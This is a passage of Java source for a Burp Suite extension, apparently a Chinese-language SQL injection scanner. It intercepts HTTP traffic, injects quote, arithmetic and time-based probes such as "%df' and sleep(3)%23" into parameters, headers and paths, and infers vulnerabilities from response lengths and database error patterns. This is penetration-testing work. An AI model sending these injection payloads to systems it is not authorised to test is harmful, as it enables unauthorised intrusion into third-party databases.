package burp;

import java.awt.BorderLayout;
import java.awt.Color;
import java.awt.Component;
import java.awt.Font;
import java.awt.GridLayout;
import java.io.BufferedReader;
import java.io.BufferedWriter;
import java.io.IOException;
import java.io.OutputStream;
import java.io.PrintWriter;
import java.lang.reflect.Method;
import java.net.URI;
import java.net.URISyntaxException;
import java.net.URLDecoder;
import java.net.URLEncoder;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.ArrayList;
import java.util.Collections;
import java.util.HashSet;
import java.util.List;
import java.util.Optional;
import java.util.Set;
import java.util.concurrent.Semaphore;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.concurrent.atomic.AtomicLong;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import javax.swing.JButton;
import javax.swing.JCheckBox;
import javax.swing.JLabel;
import javax.swing.JMenuItem;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JSplitPane;
import javax.swing.JTabbedPane;
import javax.swing.JTable;
import javax.swing.JTextArea;
import javax.swing.JTextField;
import javax.swing.SwingUtilities;
import javax.swing.table.AbstractTableModel;
import javax.swing.table.DefaultTableCellRenderer;
import javax.swing.table.TableModel;

import burp.api.montoya.BurpExtension;
import burp.api.montoya.MontoyaApi;
import burp.api.montoya.core.ToolType;
import burp.api.montoya.http.Http;
import burp.api.montoya.http.HttpMode;
import burp.api.montoya.http.handler.HttpHandler;
import burp.api.montoya.http.handler.HttpRequestToBeSent;
import burp.api.montoya.http.handler.HttpResponseReceived;
import burp.api.montoya.http.handler.RequestToBeSentAction;
import burp.api.montoya.http.handler.ResponseReceivedAction;
import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.http.message.HttpHeader;
import burp.api.montoya.http.message.params.HttpParameter;
import burp.api.montoya.http.message.params.HttpParameterType;
import burp.api.montoya.http.message.params.ParsedHttpParameter;
import burp.api.montoya.http.message.requests.HttpRequest;
import burp.api.montoya.http.message.responses.HttpResponse;
import burp.api.montoya.ui.UserInterface;
import burp.api.montoya.ui.contextmenu.ContextMenuEvent;
import burp.api.montoya.ui.contextmenu.ContextMenuItemsProvider;
import burp.api.montoya.ui.editor.HttpRequestEditor;
import burp.api.montoya.ui.editor.HttpResponseEditor;

public class BurpExtender implements BurpExtension {

    private MontoyaApi api;
    private Http http;
    private UserInterface ui;

    private PrintWriter stdout;
    private JSplitPane splitPane;
    private HttpRequestEditor requestViewer;
    private HttpResponseEditor responseViewer;

    private final List<LogEntry>   log     = Collections.synchronizedList(new ArrayList<>());
    private final List<LogEntry>   log2    = Collections.synchronizedList(new ArrayList<>());
    private final List<LogEntry>   log3    = Collections.synchronizedList(new ArrayList<>());
    private final List<RequestMd5> log4Md5 = Collections.synchronizedList(new ArrayList<>());
    private final Set<String> scannedPathValues = Collections.synchronizedSet(new HashSet<>());
    private final Set<String> scannedHeaderNames = Collections.synchronizedSet(new HashSet<>());

    // ── 基础开关 ──────────────────────────────────────────────
    private int    switchs        = 1;
    private int    clicksRepeater = 0;
    private int    clicksProxy    = 0;
    private final AtomicInteger count      = new AtomicInteger(0);
    private volatile String dataMd5Id;
    private int    isInt          = 1;
    private int    jTextAreaInt   = 0;
    private String jTextAreaData1 = "";
    private int    diyPayload1    = 1;
    private int    diyPayload2    = 0;
    private int    disableBuiltinPayloads = 0;
    private Table  logTable;
    private int    isHeader       = -1;
    private int    isPath         = 2;
    private String whiteUrl       = "*";
    private int    whiteSwitchs   = 0;
    private volatile int maxConcurrentRequests = 80;
    private volatile Semaphore requestSemaphore = new Semaphore(maxConcurrentRequests, true);
    private static final long SINGLE_REQUEST_SLOW_MS = 4000;
    private static final Set<String> HEADER_BLACKLIST = Set.of(
            "connection",
            "accept",
            "accept-language",
            "host",
            "content-length",
            "transfer-encoding"
    );
    private volatile Set<String> customHeaderBlacklist = new HashSet<>(Set.of(
            "connection",
            "accept",
            "accept-language",
            "host",
            "content-length",
            "transfer-encoding"
    ));
    private final AtomicInteger detailRefreshPending = new AtomicInteger(0);

    // ── 扫描取消机制 ──────────────────────────────────────────
    private final AtomicLong scanGeneration = new AtomicLong(0);
    private final ThreadLocal<Long> currentScanGeneration = new ThreadLocal<>();

    private static final class ScanAbortedException extends RuntimeException {
        ScanAbortedException() {
            super("scan aborted");
        }
    }

    // ── 自定义报错信息 ────────────────────────────────────────
    private static final String DEFAULT_ERROR_PATTERNS =
            "ORA-\\d{5}\n" +
                    "SQL syntax.*?MySQL\n" +
                    "Unknown column\n" +
                    "SQL syntax\n" +
                    "java.sql.SQLSyntaxErrorException\n" +
                    "Error SQL:\n" +
                    "Syntax error\n" +
                    "附近有语法错误\n" +
                    "java.sql.SQLException\n" +
                    "引号不完整\n" +
                    "System.Exception: SQL Execution Error!\n" +
                    "com.mysql.jdbc\n" +
                    "MySQLSyntaxErrorException\n" +
                    "valid MySQL result\n" +
                    "your MySQL server version\n" +
                    "MySqlClient\n" +
                    "MySqlException\n" +
                    "valid PostgreSQL result\n" +
                    "PG::SyntaxError:\n" +
                    "org.postgresql.jdbc\n" +
                    "PSQLException\n" +
                    "Microsoft SQL Native Client error\n" +
                    "ODBC SQL Server Driver\n" +
                    "SQLServer JDBC Driver\n" +
                    "com.jnetdirect.jsql\n" +
                    "macromedia.jdbc.sqlserver\n" +
                    "com.microsoft.sqlserver.jdbc\n" +
                    "Microsoft Access\n" +
                    "Access Database Engine\n" +
                    "ODBC Microsoft Access\n" +
                    "Oracle error\n" +
                    "DB2 SQL error\n" +
                    "SQLite error\n" +
                    "Sybase message\n" +
                    "SybSQLException";
    private static final String DIY_PAYLOAD_FILE = "xia_SQL_diy_payload.ini";
    private static final String DEFAULT_DIY_PAYLOAD = "%df' and sleep(3)%23\n'and '1'='1";
    private static final int MAX_JSON_DEPTH = 64;
    private static final int MAX_URL_DECODE_DEPTH = 8;
    private static final Pattern JSON_NUMBER_PATTERN =
            Pattern.compile("-?(?:0|[1-9]\\d*)(?:\\.\\d+)?(?:[eE][+-]?\\d+)?");
    private static final Pattern XML_LEAF_PATTERN =
            Pattern.compile("<(\\w+)(?:\\s+[^>]*)?>([^<]*)</\\1>", Pattern.CASE_INSENSITIVE);

    private String diyErrorText = DEFAULT_ERROR_PATTERNS;
    private volatile List<Pattern> compiledErrorPatterns = Collections.emptyList();

    // ── 日志面板 ─────────────────────────────────────────────
    private JTextArea logTextArea;

    public MyModel model = new MyModel();

    // =========================================================
    // initialize
    // =========================================================
    @Override
    public void initialize(MontoyaApi api) {
        this.api  = api;
        this.http = api.http();
        this.ui   = api.userInterface();

        stdout = new PrintWriter(new OutputStream() {
            @Override public void write(int b) {}
            @Override
            public void write(byte[] b, int off, int len) {
                api.logging().logToOutput(new String(b, off, len, StandardCharsets.UTF_8));
            }
        }, true);

        stdout.println("hello xia sql!");
        stdout.println("你好 欢迎使用 瞎注-子夜!");
        stdout.println("version:2.9.4");
        api.extension().setName("xiaSQL-ziye");
        refreshCompiledErrorPatterns();

        // HTTP 流量监听
        http.registerHttpHandler(new HttpHandler() {
            @Override
            public RequestToBeSentAction handleHttpRequestToBeSent(HttpRequestToBeSent request) {
                return RequestToBeSentAction.continueWith(request);
            }

            @Override
            public ResponseReceivedAction handleHttpResponseReceived(HttpResponseReceived response) {
                if (switchs != 1) return ResponseReceivedAction.continueWith(response);
                boolean fromRepeater = response.toolSource().isFromTool(ToolType.REPEATER);
                boolean fromProxy    = response.toolSource().isFromTool(ToolType.PROXY);
                if ((clicksRepeater == 1 && fromRepeater) || (clicksProxy == 1 && fromProxy)) {
                    HttpRequest         req = response.initiatingRequest();
                    HttpResponse        res = response;
                    HttpRequestResponse hrr = HttpRequestResponse.httpRequestResponse(req, res);
                    long scanGen = scanGeneration.get();
                    new Thread(() -> {
                        try { checkVul(hrr, 0, scanGen); }
                        catch (Exception ex) { ex.printStackTrace(stdout); }
                    }).start();
                }
                return ResponseReceivedAction.continueWith(response);
            }
        });

        // 右键菜单
        ui.registerContextMenuItemsProvider(new ContextMenuItemsProvider() {
            @Override
            public List<Component> provideMenuItems(ContextMenuEvent event) {
                List<Component> items = new ArrayList<>();
                List<HttpRequestResponse> messages = new ArrayList<>(event.selectedRequestResponses());
                if (messages.isEmpty()) {
                    try {
                        Optional<?> editorMessage = event.messageEditorRequestResponse();
                        if (editorMessage.isPresent()) {
                            Object msg = editorMessage.get();
                            if (msg instanceof HttpRequestResponse) {
                                messages.add((HttpRequestResponse) msg);
                            } else {
                                try {
                                    Method rrMethod = msg.getClass().getMethod("requestResponse");
                                    Object rr = rrMethod.invoke(msg);
                                    if (rr instanceof HttpRequestResponse) {
                                        messages.add((HttpRequestResponse) rr);
                                    }
                                } catch (Exception ignored) {}
                            }
                        }
                    } catch (Exception ignored) {}
                }
                if (messages.isEmpty()) return items;
                JMenuItem item = new JMenuItem("Send to xia SQL");
                item.addActionListener(e -> {
                    if (switchs != 1) { stdout.println("插件xia SQL关闭状态！"); return; }
                    long scanGen = scanGeneration.get();
                    new Thread(() -> {
                        try { checkVul(messages.get(0), 1024, scanGen); }
                        catch (Exception ex) { ex.printStackTrace(stdout); }
                    }).start();
                });
                items.add(item);
                return items;
            }
        });

        SwingUtilities.invokeLater(this::buildUi);
    }

    // =========================================================
    // 构建 UI
    // =========================================================
    private void buildUi() {
        splitPane = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT);

        // ── 大左侧：上部(主表+结果表左右并排) / 下部(请求响应) ──
        JSplitPane bigLeftPanel = new JSplitPane(JSplitPane.VERTICAL_SPLIT);

        // 上部：主表(左) + 结果表(右) 水平并排
        JSplitPane tablesSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT);

        logTable = new Table(BurpExtender.this);
        JPanel logPanel = new JPanel(new GridLayout(1, 1));
        JScrollPane logScrollPane = new JScrollPane(logTable);
        logPanel.add(logScrollPane);

        TableLog2 table2 = new TableLog2(model);
        JPanel resultPanel = new JPanel(new BorderLayout());
        JLabel resultLabel = new JLabel("  SQL Injection Results (详细结果)");
        resultLabel.setOpaque(true);
        resultLabel.setBackground(new Color(230, 230, 230));
        resultLabel.setFont(new Font("Dialog", Font.BOLD, 14));
        JScrollPane resultScrollPane = new JScrollPane(table2);
        resultPanel.setBorder(null);
        resultScrollPane.setBorder(logScrollPane.getBorder());
        resultScrollPane.setViewportBorder(logScrollPane.getViewportBorder());
        resultPanel.add(resultLabel, BorderLayout.NORTH);
        resultPanel.add(resultScrollPane, BorderLayout.CENTER);

        tablesSplit.setLeftComponent(logPanel);
        tablesSplit.setRightComponent(resultPanel);
        tablesSplit.setResizeWeight(0.5);
        tablesSplit.setDividerLocation(480);

        // 下部：请求/响应
        JTabbedPane reqRespTabs = new JTabbedPane();
        requestViewer  = ui.createHttpRequestEditor();
        responseViewer = ui.createHttpResponseEditor();
        reqRespTabs.addTab("Request",  requestViewer.uiComponent());
        reqRespTabs.addTab("Response", responseViewer.uiComponent());

        bigLeftPanel.setTopComponent(tablesSplit);
        bigLeftPanel.setBottomComponent(reqRespTabs);
        bigLeftPanel.setResizeWeight(0.5);
        bigLeftPanel.setDividerLocation(400);

        // ── 右侧控制面板 ────────────────────────────────────
        JSplitPane rightPanel = new JSplitPane(JSplitPane.VERTICAL_SPLIT);
        JPanel ctrlPanel = new JPanel(new GridLayout(20, 1));
        ctrlPanel.add(new JLabel("插件名：瞎注 author：子夜"));
        ctrlPanel.add(new JLabel("blog:sunwu.world"));
        ctrlPanel.add(new JLabel("版本：xia SQL V3.3二开版本"));
        ctrlPanel.add(new JLabel("感谢名单：算命瞎子"));

        JCheckBox chkbox1 = new JCheckBox("启动插件", true);
        JCheckBox chkbox2 = new JCheckBox("监控Repeater");
        JCheckBox chkbox3 = new JCheckBox("监控Proxy");
        JCheckBox chkbox4 = new JCheckBox("测试Path", true);
        JCheckBox chkbox8 = new JCheckBox("测试Header");
        JCheckBox chkboxDisableBuiltin = new JCheckBox("禁用内置Payload");
        JTextField textField = new JTextField("*");
        JTextField concurrencyField = new JTextField("80");
        JTextField headerBlacklistField = new JTextField("Connection,Accept,Accept-Language,Host,Content-Length,Transfer-Encoding");
        JButton btn1 = new JButton("清空列表");
        JButton btn3 = new JButton("启动白名单");
        JButton btnConcurrency = new JButton("设置最大并发");
        JButton btnHeaderBlacklist = new JButton("设置Header黑名单");

        ctrlPanel.add(chkbox1);
        ctrlPanel.add(chkbox2);
        ctrlPanel.add(chkbox3);
        ctrlPanel.add(chkbox4);
        ctrlPanel.add(chkbox8);
        ctrlPanel.add(chkboxDisableBuiltin);
        ctrlPanel.add(new JLabel("Header黑名单(逗号分隔)"));
        ctrlPanel.add(headerBlacklistField);
        ctrlPanel.add(btnHeaderBlacklist);
        ctrlPanel.add(new JLabel("全局最大并发请求数"));
        ctrlPanel.add(concurrencyField);
        ctrlPanel.add(btnConcurrency);
        ctrlPanel.add(btn1);
        ctrlPanel.add(new JLabel("白名单目标支持逗号分隔，例如 *.baidu.com"));
        ctrlPanel.add(textField);
        ctrlPanel.add(btn3);

        // ── 右侧 Tab ────────────────────────────────────────
        JTabbedPane tabDiy = new JTabbedPane();

        // Tab1：自定义 payload
        JPanel yx1Panel = new JPanel(new BorderLayout());
        JPanel yx1Top   = new JPanel(new GridLayout(5, 1));
        JCheckBox chkbox5 = new JCheckBox("自定义payload");
        JCheckBox chkbox6 = new JCheckBox("自定义payload中空格url编码", true);
        JCheckBox chkbox7 = new JCheckBox("自定义payload中参数值置空");
        JButton   btn2    = new JButton("加载/重新加载payload");
        yx1Top.add(new JLabel("修改payload后记得点击加载"));
        yx1Top.add(chkbox5);
        yx1Top.add(chkbox6);
        yx1Top.add(chkbox7);
        yx1Top.add(btn2);

        JTextArea jta = new JTextArea(DEFAULT_DIY_PAYLOAD, 18, 16);
        jta.setText(loadDiyPayloadText());
        jta.setForeground(Color.BLACK);
        jta.setFont(new Font("楷体", Font.BOLD, 16));
        jta.setBackground(Color.LIGHT_GRAY);
        jta.setEditable(false);
        yx1Panel.add(yx1Top, BorderLayout.NORTH);
        yx1Panel.add(new JScrollPane(jta), BorderLayout.CENTER);
        tabDiy.addTab("自定义SQL语句", yx1Panel);

        // Tab2：自定义报错信息
        JSplitPane yx2Sp = new JSplitPane(JSplitPane.VERTICAL_SPLIT);
        JPanel yx2Top = new JPanel();
        JCheckBox chkboxDiyError = new JCheckBox("启用自定义报错信息（支持正则表达式）", true);
        yx2Top.add(chkboxDiyError);
        JTextArea diyErrorJta = new JTextArea(DEFAULT_ERROR_PATTERNS, 18, 24);
        diyErrorJta.setEditable(false);
        diyErrorJta.setBackground(Color.LIGHT_GRAY);
        diyErrorJta.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 13));
        diyErrorText = diyErrorJta.getText();
        JPanel yx2Bottom = new JPanel(new GridLayout(1, 1));
        yx2Bottom.add(new JScrollPane(diyErrorJta));
        yx2Sp.setTopComponent(yx2Top);
        yx2Sp.setBottomComponent(yx2Bottom);
        yx2Sp.setResizeWeight(0.15);
        tabDiy.addTab("自定义报错信息", yx2Sp);

        // Tab3：日志
        JSplitPane yx3Sp = new JSplitPane(JSplitPane.VERTICAL_SPLIT);
        JPanel yx3Top = new JPanel();
        JButton logBtn = new JButton("清空日志");
        yx3Top.add(logBtn);
        logTextArea = new JTextArea("");
        logTextArea.setEditable(false);
        logTextArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        JPanel yx3Bottom = new JPanel(new GridLayout(1, 1));
        yx3Bottom.add(new JScrollPane(logTextArea));
        yx3Sp.setTopComponent(yx3Top);
        yx3Sp.setBottomComponent(yx3Bottom);
        yx3Sp.setResizeWeight(0.1);
        tabDiy.addTab("日志", yx3Sp);

        rightPanel.setTopComponent(ctrlPanel);
        rightPanel.setBottomComponent(tabDiy);

        splitPane.setLeftComponent(bigLeftPanel);
        splitPane.setRightComponent(rightPanel);
        splitPane.setDividerLocation(1000);

        // ── 事件绑定 ─────────────────────────────────────────
        chkbox1.addItemListener(e -> {
            switchs = chkbox1.isSelected() ? 1 : 0;
            stdout.println(chkbox1.isSelected() ? "插件xia SQL启动" : "插件xia SQL关闭");
        });
        chkbox2.addItemListener(e -> {
            clicksRepeater = chkbox2.isSelected() ? 1 : 0;
            stdout.println((chkbox2.isSelected() ? "启动" : "关闭") + " 监控Repeater");
        });
        chkbox3.addItemListener(e -> {
            clicksProxy = chkbox3.isSelected() ? 1 : 0;
            stdout.println((chkbox3.isSelected() ? "启动" : "关闭") + " 监控Proxy");
        });
        chkbox4.addItemListener(e -> {
            isPath = chkbox4.isSelected() ? 2 : -1;
            stdout.println((chkbox4.isSelected() ? "启动" : "关闭") + " 测试Path");
        });
        chkbox5.addItemListener(e -> {
            if (chkbox5.isSelected()) {
                jta.setEditable(true);
                jta.setBackground(Color.WHITE);
                jTextAreaInt   = 1;
                jTextAreaData1 = (diyPayload1 == 1) ? jta.getText().replace(" ", "%20") : jta.getText();
                stdout.println("启动 自定义payload");
            } else {
                jta.setEditable(false);
                jta.setBackground(Color.LIGHT_GRAY);
                jTextAreaInt = 0;
                stdout.println("关闭 自定义payload");
            }
        });
        chkbox6.addItemListener(e -> {
            if (chkbox6.isSelected()) {
                diyPayload1    = 1;
                jTextAreaData1 = jta.getText().replace(" ", "%20");
                stdout.println("启动 空格url编码");
            } else {
                diyPayload1    = 0;
                jTextAreaData1 = jta.getText();
                stdout.println("关闭 空格url编码");
            }
        });
        chkbox7.addItemListener(e -> {
            diyPayload2 = chkbox7.isSelected() ? 1 : 0;
            stdout.println((chkbox7.isSelected() ? "启动" : "关闭") + " 自定义payload参数值置空");
        });
        chkbox8.addItemListener(e -> {
            isHeader = chkbox8.isSelected() ? 2 : -1;
            stdout.println((chkbox8.isSelected() ? "启动" : "关闭") + " 测试Header");
        });
        chkboxDisableBuiltin.addItemListener(e -> {
            disableBuiltinPayloads = chkboxDisableBuiltin.isSelected() ? 1 : 0;
            stdout.println((chkboxDisableBuiltin.isSelected() ? "启动" : "关闭") + " 禁用内置Payload");
        });
        chkboxDiyError.addItemListener(e -> {
            if (chkboxDiyError.isSelected()) {
                diyErrorText = diyErrorJta.getText();
                refreshCompiledErrorPatterns();
                diyErrorJta.setEditable(false);
                diyErrorJta.setBackground(Color.LIGHT_GRAY);
                stdout.println("启用 自定义报错信息");
            } else {
                diyErrorJta.setEditable(true);
                diyErrorJta.setBackground(Color.WHITE);
                diyErrorText = DEFAULT_ERROR_PATTERNS;
                refreshCompiledErrorPatterns();
                stdout.println("关闭 自定义报错信息（保留默认规则）");
            }
        });
        btn1.addActionListener(e -> {
            cancelAllScans();
            log.clear(); log2.clear(); log3.clear(); log4Md5.clear(); scannedPathValues.clear(); scannedHeaderNames.clear();
            count.set(0);
            fireTableDataChanged();
            model.fireTableDataChanged();
        });
        btn2.addActionListener(e -> {
            jTextAreaData1 = (diyPayload1 == 1) ? jta.getText().replace(" ", "%20") : jta.getText();
            if (saveDiyPayloadText(jTextAreaData1)) {
                stdout.println("payload 已加载");
            } else {
                stdout.println("payload 保存失败，请检查文件权限");
            }
        });
        textField.setEditable(true);
        textField.setForeground(Color.BLACK);
        btn3.addActionListener(e -> {
            if (btn3.getText().equals("启动白名单")) {
                btn3.setText("关闭白名单");
                whiteUrl = textField.getText() == null ? "*" : textField.getText().trim();
                if (whiteUrl.isEmpty()) whiteUrl = "*";
                whiteSwitchs = 1;
                textField.setEditable(false);
                textField.setForeground(Color.GRAY);
                stdout.println("已启用白名单: " + whiteUrl);
            } else {
                btn3.setText("启动白名单");
                whiteSwitchs = 0;
                textField.setEditable(true);
                textField.setForeground(Color.BLACK);
                stdout.println("已关闭白名单");
            }
        });
        btnConcurrency.addActionListener(e -> {
            String text = concurrencyField.getText() == null ? "" : concurrencyField.getText().trim();
            int value;
            try {
                value = Integer.parseInt(text);
            } catch (Exception ex) {
                stdout.println("最大并发设置失败：请输入正整数");
                return;
            }
            if (value <= 0) {
                stdout.println("最大并发设置失败：请输入正整数");
                return;
            }
            maxConcurrentRequests = value;
            requestSemaphore = new Semaphore(maxConcurrentRequests, true);
            stdout.println("最大并发请求数已设置为 " + maxConcurrentRequests);
        });
        btnHeaderBlacklist.addActionListener(e -> {
            String text = headerBlacklistField.getText() == null ? "" : headerBlacklistField.getText().trim();
            Set<String> parsed = parseHeaderBlacklist(text);
            customHeaderBlacklist = parsed;
            stdout.println("Header黑名单已设置为: " + String.join(",", parsed));
        });
        logBtn.addActionListener(e -> logTextArea.setText(""));

        api.userInterface().registerSuiteTab("xia SQL", splitPane);
    }

    // =========================================================
    // 漏洞检测核心逻辑
    // =========================================================
    private void checkVul(HttpRequestResponse baseRequestResponse, int toolFlag, long scanGen) {
        currentScanGeneration.set(scanGen);
        HttpRequest  req     = baseRequestResponse.request();
        HttpResponse resp    = baseRequestResponse.response();
        String       scanId  = "RID-" + System.nanoTime();
        try {
            if (scanGeneration.get() != scanGen) {
                throw new ScanAbortedException();
            }
            int    isAdd       = 0;
            String changeSign1 = "";

            String requestHost = extractHost(req.url().toString());

            List<ScanTarget> targets = buildScanTargets(req);
            String requestBase = req.url().toString().split("\\?")[0];

            // 白名单过滤
            if (whiteSwitchs == 1) {
                if (!isWhitelistedHost(requestHost, whiteUrl)) {
                    appendLog("不是白名单目标 host=" + requestHost + " url=" + requestBase);
                    return;
                }
            }

            // 静态文件过滤
            if (toolFlag != 1024) {
                String[] staticFiles = {"jpg","png","gif","css","js","pdf","mp3","mp4","avi"};
                String[] parts = requestBase.split("\\.");
                String ext = parts[parts.length - 1].toLowerCase();
                for (String s : staticFiles) {
                    if (ext.equals(s)) { appendLog("静态文件跳过：" + requestBase); return; }
                }
            }

            // 构建 MD5 去重 key
            for (ScanTarget target : targets) {
                if (target.isHeaderTarget || target.isPathTarget || target.isXmlTarget || target.isJsonPathTarget || target.isEncodedXmlTarget || target.isEncodedJsonTarget || target.paramType == HttpParameterType.URL || target.paramType == HttpParameterType.BODY ||
                        target.paramType == HttpParameterType.JSON || target.paramType == HttpParameterType.MULTIPART_ATTRIBUTE) {
                    isAdd = 1;
                    requestBase += "+" + target.name;
                }
            }
            requestBase += "+" + req.method();
            String requestMd5 = md5(requestBase);

            synchronized (log4Md5) {
                for (RequestMd5 i : log4Md5) {
                    if (i.md5Data.equals(requestMd5) && toolFlag != 1024) return;
                }
            }
            if (isAdd == 0) return;

            synchronized (log4Md5) {
                log4Md5.add(new RequestMd5(requestMd5));
            }

            if (resp == null || resp.statusCode() < 200 || resp.statusCode() >= 300) {
                appendLog(scanId + " 无响应或响应非2xx：" + req.url());
                return;
            }

            appendLog(scanId + " 开始检测 URL=" + req.url() + " 方法=" + req.method());

            // 添加主表占位行
            synchronized (log) {
                int row = log.size();
                log.add(new LogEntry(count.getAndIncrement(), toolFlag, baseRequestResponse,
                        req.url().toString(), "", "", "", requestMd5, 0, "run……", 999, false));
                SwingUtilities.invokeLater(() -> {
                    fireTableRowsInserted(row, row);
                    if (logTable != null && logTable.getSelectedRow() < 0) {
                        logTable.setRowSelectionInterval(row, row);
                    }
                });
            }

            int baseRespLen = resp.body().length();
            boolean anyVulnFound = false;

            for (ScanTarget target : targets) {
                boolean valid = target.isHeaderTarget || target.isPathTarget || target.isXmlTarget || target.isJsonPathTarget || target.isEncodedXmlTarget || target.isEncodedJsonTarget || target.paramType == HttpParameterType.URL ||
                        target.paramType == HttpParameterType.BODY || target.paramType == HttpParameterType.JSON || target.paramType == HttpParameterType.MULTIPART_ATTRIBUTE;
                if (!valid) continue;

                String key   = target.name;
                String value = target.value;
                appendLog(scanId + " 测试参数：url=" + req.url() + " param=" + key + " value=" + value);
                int sentRequests = 0;
                boolean slowDetected = false;
                long quickBaselineCost = Long.MAX_VALUE;
                List<LogEntry> paramEntries = new ArrayList<>();
                List<LogEntry> quoteEntries = new ArrayList<>();
                List<LogEntry> numEntries = new ArrayList<>();
                List<LogEntry> commaEntries = new ArrayList<>();
                List<LogEntry> parenCloseEntries = new ArrayList<>();
                List<LogEntry> expEntries = new ArrayList<>();
                List<LogEntry> divEntries = new ArrayList<>();
                List<LogEntry> sleepEntries = new ArrayList<>();
                List<LogEntry> backtickEntries = new ArrayList<>();
                List<LogEntry> diyEntries = new ArrayList<>();
                List<LogEntry> fuzzyEntries = new ArrayList<>();

                boolean quoteVuln = false;
                boolean stopAfterCurrentRule = false;
                boolean numVuln = false;
                boolean commaVuln = false;
                boolean parenCloseVuln = false;
                boolean dmOrderbyVuln = false;
                boolean db2OrderbyVuln = false;
                boolean fuzzyVuln = false;
                boolean backtickVuln = false;
                boolean expVuln = false;
                boolean divVuln = false;
                boolean sleepVuln = false;
                boolean errorVuln = false;
                String errorSign = "";
                int len1 = 0, len2 = 0, len3 = 0, len4 = 0;

                if (disableBuiltinPayloads != 1) {

                    // ================================================================
                    // 新注入判断逻辑：发送 1~4 个单引号，根据响应长度规律判断注入            //
                    // 规则：
                    //   设 len1=len('), len2=len(''), len3=len('''), len4=len('''')
                    //   满足以下三个条件即判定为 SQL 注入：
                    //     ① |len2 - len4| <= 5   （偶数引号长度相近）
                    //     ② |len1 - len3| <= 5   （奇数引号长度相近）
                    //     ③ |len1 - len2| > 5    （奇偶引号长度差异明显）
                    // ================================================================

                    // 发送四个基础 payload 并收集响应长度
                    int[] quoteLens = new int[4]; // 下标 0=', 1='', 2=''', 3=''''
                    HttpRequestResponse[] quoteResults = new HttpRequestResponse[4];
                    String[] quotePayloads = {"'", "''", "'''", "''''"};

                    for (int qi = 0; qi < 4; qi++) {
                        HttpRequest qReq = buildMutatedRequest(req, target, value + quotePayloads[qi]);
                        long t1 = System.currentTimeMillis();
                        HttpRequestResponse qResult = sendRequestWithInterval(qReq);
                        long cost = System.currentTimeMillis() - t1;
                        sentRequests++;
                        if (cost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                        quoteResults[qi] = qResult;
                        HttpResponse qResp = qResult.response();
                        boolean qOk = (qResp != null && qResp.statusCode() >= 200 && qResp.statusCode() < 300);
                        if (qOk && cost < quickBaselineCost) quickBaselineCost = cost;
                        quoteLens[qi] = qOk ? qResp.body().length() : 0;

                        // 记录到详情表
                        int code = qOk ? qResp.statusCode() : 0;
                        HttpRequestResponse qDisplay = buildDisplayMessage(qReq, qResult);
                        LogEntry detail = addDetailEntry(new LogEntry(count.get(), toolFlag, qDisplay,
                                qReq.url().toString(),
                                key, value + quotePayloads[qi], "", requestMd5, (int) cost, "end", code, false));
                        paramEntries.add(detail);
                        quoteEntries.add(detail);
                    }

                    len1 = quoteLens[0]; // '
                    len2 = quoteLens[1]; // ''
                    len3 = quoteLens[2]; // '''
                    len4 = quoteLens[3]; // ''''

                    appendLog(String.format("  引号测试 [%s] len('=%d, ''=%d, '''=%d, ''''=%d)",
                            key, len1, len2, len3, len4));

                    boolean cond1 = Math.abs(len2 - len4) <= 5; // 偶数引号长度相近
                    boolean cond2 = Math.abs(len1 - len3) <= 5; // 奇数引号长度相近
                    boolean cond3 = Math.abs(len1 - len2) > 5;  // 奇偶引号长度差异明显

                    quoteVuln = cond1 && cond2 && cond3;
                    stopAfterCurrentRule = quoteVuln;

                    // 数字参数检测：value-0-0-0 / value-abc
                    numVuln = false;
                    if (!stopAfterCurrentRule && isInt == 1 && value.matches("^-?\\d+(\\.\\d+)?$")) {
                        String baseBody = resp.bodyToString();

                        String firstPayloadValue = value + "-0-0-0";
                        HttpRequest firstReq = buildMutatedRequest(req, target, firstPayloadValue);

                        long t1 = System.currentTimeMillis();
                        HttpRequestResponse firstResult = sendRequestWithInterval(firstReq);
                        long firstCost = System.currentTimeMillis() - t1;
                        sentRequests++;
                        if (firstCost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                        HttpResponse firstResp = firstResult.response();
                        boolean firstOk = (firstResp != null && firstResp.statusCode() >= 200 && firstResp.statusCode() < 300);
                        if (firstOk && firstCost < quickBaselineCost) quickBaselineCost = firstCost;

                        int firstCode = firstOk ? firstResp.statusCode() : 0;
                        HttpRequestResponse firstDisplay = buildDisplayMessage(firstReq, firstResult);
                        LogEntry firstDetail = addDetailEntry(new LogEntry(count.get(), toolFlag, firstDisplay,
                                firstReq.url().toString(),
                                key, firstPayloadValue, "", requestMd5, (int) firstCost, "end", firstCode, false));
                        paramEntries.add(firstDetail);
                        numEntries.add(firstDetail);

                        double simBaseFirst = 0.0;
                        if (firstOk) {
                            simBaseFirst = textSimilarity(baseBody, firstResp.bodyToString());
                        }

                        appendLog(String.format("  数字测试 [%s] sim(base, value-0-0-0)=%.4f",
                                key, simBaseFirst));

                        if (firstOk && simBaseFirst > 0.90) {
                            String secondPayloadValue = value + "-abc";
                            HttpRequest secondReq = buildMutatedRequest(req, target, secondPayloadValue);

                            long t2 = System.currentTimeMillis();
                            HttpRequestResponse secondResult = sendRequestWithInterval(secondReq);
                            long secondCost = System.currentTimeMillis() - t2;
                            sentRequests++;
                            if (secondCost > SINGLE_REQUEST_SLOW_MS) slowDetected = true;
                            HttpResponse secondResp = secondResult.response();
                            boolean secondOk = (secondResp != null && secondResp.statusCode() >= 200 && secondResp.statusCode() < 300);
                            if (secondOk && secondCost < quickBaselineCost) quickBaselineCost = secondCost;

                            int secondCode = secondOk ? secondResp.statusCode() : 0;
                            HttpRequestResponse secondDisplay = buildDisplayMessage(secondReq, secondResult);
                            LogEntry secondDetail = addDetailEntry(new LogEntry(count.get(), toolFlag, secondDisplay,
                                    secondReq.url().toString(),
                                    key, secondPayloadValue, "", requestMd5, (int) secondCost, "end", secondCode, false));
                            paramEntries.add(secondDetail);
                            numEntries.add(secondDetail);

                            if (secondOk) {
                                String firstBody = firstResp.bodyToString();
                                String secondBody = secondResp.bodyToString();
                                double simBaseSecond = textSimilarity(baseBody, secondBody);
